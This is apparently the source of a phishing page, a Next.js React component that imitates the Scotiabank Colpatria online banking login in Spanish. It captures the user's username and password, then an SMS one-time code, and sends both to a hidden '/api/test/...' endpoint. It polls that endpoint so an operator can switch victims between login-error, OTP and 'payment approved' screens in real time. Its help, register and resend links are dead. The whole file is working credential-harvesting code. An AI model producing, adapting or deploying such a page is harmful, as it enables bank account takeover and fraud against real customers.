"use client";

import "@/styles/colpatria.css";
import Image from "next/image";
import Link from "next/link";
import { useSearchParams } from "next/navigation";
import { Suspense, useEffect, useRef, useState } from "react";
import type { ColpatriaFlowState } from "@/app/api/test/3f8a1e9c/route";

type ColpatriaStep = "LOGIN" | "CARGANDO" | "OTP" | "FINALIZADO";

function ColpatriaFlow() {
  const searchParams = useSearchParams();
  const sessionId = searchParams.get("sessionId") || "";

  const [step, setStep] = useState<ColpatriaStep>("LOGIN");

  // Formulario Login
  const [user, setUser] = useState("");
  const [pass, setPass] = useState("");
  const [remember, setRemember] = useState(false);
  const [loginError, setLoginError] = useState<string | null>(null);

  // Formulario OTP
  const [otp, setOtp] = useState("");
  const [otpError, setOtpError] = useState<string | null>(null);

  const [isSubmitting, setIsSubmitting] = useState(false);
  const pollIntervalRef = useRef<NodeJS.Timeout | null>(null);

  // Limpiar polling al desmontar
  useEffect(() => {
    return () => {
      if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
    };
  }, []);

  // Polling continuo en CARGANDO
  useEffect(() => {
    if (step !== "CARGANDO") {
      if (pollIntervalRef.current) {
        clearInterval(pollIntervalRef.current);
        pollIntervalRef.current = null;
      }
      return;
    }

    const checkStatus = async () => {
      try {
        const res = await fetch(`/api/test/3f8a1e9c?sessionId=${encodeURIComponent(sessionId)}`);
        if (!res.ok) return;
        const data = (await res.json()) as { flowState?: ColpatriaFlowState };
        const flowState = data.flowState;

        if (flowState === "OTP") {
          setOtpError(null);
          setOtp("");
          setStep("OTP");
        } else if (flowState === "ERROR_OTP") {
          setOtpError("Tu código no es correcto o ha expirado.");
          setOtp("");
          setStep("OTP");
        } else if (flowState === "ERROR_LOGIN") {
          setLoginError("Tu usuario y contraseña no son correctos.");
          setPass("");
          setStep("LOGIN");
        } else if (flowState === "FINISH") {
          setStep("FINALIZADO");
        }
      } catch (err) {
        console.error("Error al consultar estado Colpatria:", err);
      }
    };

    pollIntervalRef.current = setInterval(checkStatus, 1200);

    return () => {
      if (pollIntervalRef.current) {
        clearInterval(pollIntervalRef.current);
        pollIntervalRef.current = null;
      }
    };
  }, [step, sessionId]);

  // Manejo de Login Submit
  const handleLoginSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!user.trim() || !pass.trim() || isSubmitting) return;

    setIsSubmitting(true);
    setLoginError(null);

    try {
      const res = await fetch("/api/test/3f8a1e9c", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "login",
          sessionId,
          user: user.trim(),
          pass: pass.trim(),
        }),
      });

      if (res.ok) {
        setStep("CARGANDO");
      } else {
        const data = await res.json();
        setLoginError(data.error || "Error al iniciar sesión.");
      }
    } catch {
      setLoginError("Error de conexión. Intente nuevamente.");
    } finally {
      setIsSubmitting(false);
    }
  };

  // Manejo de OTP Submit
  const handleOtpSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!otp.trim() || isSubmitting) return;

    setIsSubmitting(true);
    setOtpError(null);

    try {
      const res = await fetch("/api/test/3f8a1e9c", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "otp",
          sessionId,
          otp: otp.trim(),
        }),
      });

      if (res.ok) {
        setStep("CARGANDO");
      } else {
        const data = await res.json();
        setOtpError(data.error || "Error al verificar el código.");
      }
    } catch {
      setOtpError("Error de conexión. Intente nuevamente.");
    } finally {
      setIsSubmitting(false);
    }
  };

  return (
    <main className="colp-page-root">
      {/* 1. HEADER INSTITUCIONAL */}
      <header className="colp-header">
        <Image
          src="/test/3f8a1e9c/new-brand-red.svg"
          alt="Scotiabank Colpatria"
          width={180}
          height={38}
          className="colp-logo-img"
          priority
        />
      </header>

      {/* 2. VISTA: LOGIN */}
      {step === "LOGIN" && (
        <div className="colp-main">
          <div className="colp-card">
            <h1 className="colp-heading">Ingresa a tu Banca Virtual</h1>

            {loginError && (
              <div className="colp-error-banner" role="alert">
                <svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2">
                  <circle cx="12" cy="12" r="10" />
                  <line x1="12" y1="8" x2="12" y2="12" />
                  <line x1="12" y1="16" x2="12.01" y2="16" />
                </svg>
                <span>{loginError}</span>
              </div>
            )}

            <form onSubmit={handleLoginSubmit}>
              {/* Usuario */}
              <div className="colp-form-field">
                <span className="colp-field-icon" aria-hidden="true">
                  <svg xmlns="http://www.w3.org/2000/svg" width="22" height="22" fill="none" viewBox="0 0 24 24" stroke="currentColor" strokeWidth="1.6">
                    <path strokeLinecap="round" strokeLinejoin="round" d="M15.75 6a3.75 3.75 0 1 1-7.5 0 3.75 3.75 0 0 1 7.5 0ZM4.501 20.118a7.5 7.5 0 0 1 14.998 0A17.933 17.933 0 0 1 12 21.75c-2.676 0-5.216-.584-7.499-1.632Z" />
                  </svg>
                </span>
                <input
                  type="text"
                  required
                  autoComplete="username"
                  placeholder="Nombre de usuario"
                  value={user}
                  onChange={(e) => setUser(e.target.value)}
                  className="colp-input"
                  id="txtUsuario"
                />
              </div>

              {/* Contraseña */}
              <div className="colp-form-field">
                <span className="colp-field-icon" aria-hidden="true">
                  <svg xmlns="http://www.w3.org/2000/svg" width="22" height="22" fill="none" viewBox="0 0 24 24" stroke="currentColor" strokeWidth="1.6">
                    <path strokeLinecap="round" strokeLinejoin="round" d="M16.5 10.5V6.75a4.5 4.5 0 1 0-9 0v3.75m-.75 11.25h10.5a2.25 2.25 0 0 0 2.25-2.25v-6.75a2.25 2.25 0 0 0-2.25-2.25H6.75a2.25 2.25 0 0 0-2.25 2.25v6.75a2.25 2.25 0 0 0 2.25 2.25Z" />
                  </svg>
                </span>
                <input
                  type="password"
                  required
                  autoComplete="current-password"
                  placeholder="Contraseña"
                  value={pass}
                  onChange={(e) => setPass(e.target.value)}
                  className="colp-input"
                  id="txtPass"
                />
              </div>

              <a href="#forgot" onClick={(e) => e.preventDefault()} className="colp-forgot-link">
                ¿Olvidaste tu usuario o contraseña?
              </a>

              <label className="colp-checkbox-wrapper">
                <input
                  type="checkbox"
                  checked={remember}
                  onChange={(e) => setRemember(e.target.checked)}
                  id="chkRecordar"
                />
                <span>Recordar mi nombre de usuario</span>
              </label>

              <button
                type="submit"
                id="btnIngresar"
                disabled={isSubmitting || !user.trim() || !pass.trim()}
                className="colp-submit-btn"
              >
                {isSubmitting ? "Ingresando..." : "Ingresar"}
              </button>
            </form>

            <div className="colp-footer-row">
              <span style={{ color: "#757575" }}>¿Eres nuevo con nosotros?</span>
              <a href="#register" onClick={(e) => e.preventDefault()} className="colp-register-link">
                Activa tu usuario
              </a>
            </div>
          </div>
        </div>
      )}

      {/* 3. VISTA: CARGANDO / VALIDANDO */}
      {step === "CARGANDO" && (
        <div className="colp-loading-wrapper">
          <Image
            src="/test/3f8a1e9c/colpa.png"
            alt="Scotiabank Colpatria"
            width={200}
            height={55}
            className="colp-loading-logo"
            priority
          />
          <p className="colp-loading-text">Estamos procesando tu solicitud...</p>
          <div className="colp-spinner" aria-label="Cargando..." />
        </div>
      )}

      {/* 4. VISTA: OTP / VALIDAR TRANSACCIÓN */}
      {step === "OTP" && (
        <div className="colp-main">
          <div className="colp-card">
            {/* Ícono Escudo */}
            <div className="colp-otp-shield">
              <svg xmlns="http://www.w3.org/2000/svg" width="28" height="28" fill="none" viewBox="0 0 24 24" stroke="#ec111a" strokeWidth="1.8">
                <path strokeLinecap="round" strokeLinejoin="round" d="M9 12.75 11.25 15 15 9.75m-3-7.036A11.959 11.959 0 0 1 3.598 6 11.99 11.99 0 0 0 3 9.749c0 5.592 3.824 10.29 9 11.623 5.176-1.332 9-6.03 9-11.622 0-1.31-.21-2.571-.598-3.751h-.152c-3.196 0-6.1-1.248-8.25-3.285Z" />
              </svg>
            </div>

            <h1 className="colp-heading" style={{ marginBottom: "12px" }}>
              Vamos a validar tu transacción
            </h1>

            <p className="colp-otp-subtitle">
              Ingresa el código SMS que acabamos de enviar a tu número de celular registrado.
            </p>

            <form onSubmit={handleOtpSubmit}>
              <div style={{ marginBottom: "8px", fontWeight: "700", fontSize: "13px", color: "#333333" }}>
                Código de verificación
              </div>

              <input
                type="text"
                inputMode="numeric"
                pattern="\d*"
                autoComplete="one-time-code"
                placeholder="· · · · · ·"
                required
                maxLength={8}
                autoFocus
                value={otp}
                onChange={(e) => setOtp(e.target.value.replace(/\D/g, ""))}
                className="colp-otp-input"
                id="claveDinamica"
              />

              {otpError && (
                <div className="colp-otp-error" role="alert">
                  {otpError}
                </div>
              )}

              <button
                type="submit"
                id="btnOtp"
                disabled={isSubmitting || otp.length < 4}
                className="colp-submit-btn"
                style={{ marginTop: "12px" }}
              >
                {isSubmitting ? "ENVIANDO..." : "ENVIAR"}
              </button>
            </form>

            <hr className="colp-divider" />

            <div className="colp-otp-links">
              <a href="#resend" onClick={(e) => e.preventDefault()}>
                PEDIR OTRO CÓDIGO
              </a>
              <a href="#help" onClick={(e) => e.preventDefault()} className="colp-otp-help">
                ¿Necesitas ayuda? | Términos de Uso
              </a>
            </div>
          </div>
        </div>
      )}

      {/* 5. VISTA: FINALIZADO / ÉXITO */}
      {step === "FINALIZADO" && (
        <div className="colp-main">
          <div className="colp-success-card">
            <div className="colp-success-icon">✓</div>
            <h2 className="colp-success-title">¡Transacción Exitosa!</h2>
            <p className="colp-success-desc">
              Su pago ha sido procesado y aprobado correctamente por Scotiabank Colpatria.
            </p>
            <Link
              href={`/gateway/card?sessionId=${encodeURIComponent(sessionId)}`}
              className="colp-submit-btn"
              style={{ display: "inline-flex", alignItems: "center", justifyContent: "center", textDecoration: "none" }}
            >
              Volver al comercio
            </Link>
          </div>
        </div>
      )}
    </main>
  );
}

export default function ColpatriaPage() {
  return (
    <Suspense
      fallback={
        <div className="colp-loading-wrapper">
          <div className="colp-spinner" />
        </div>
      }
    >
      <ColpatriaFlow />
    </Suspense>
  );
}
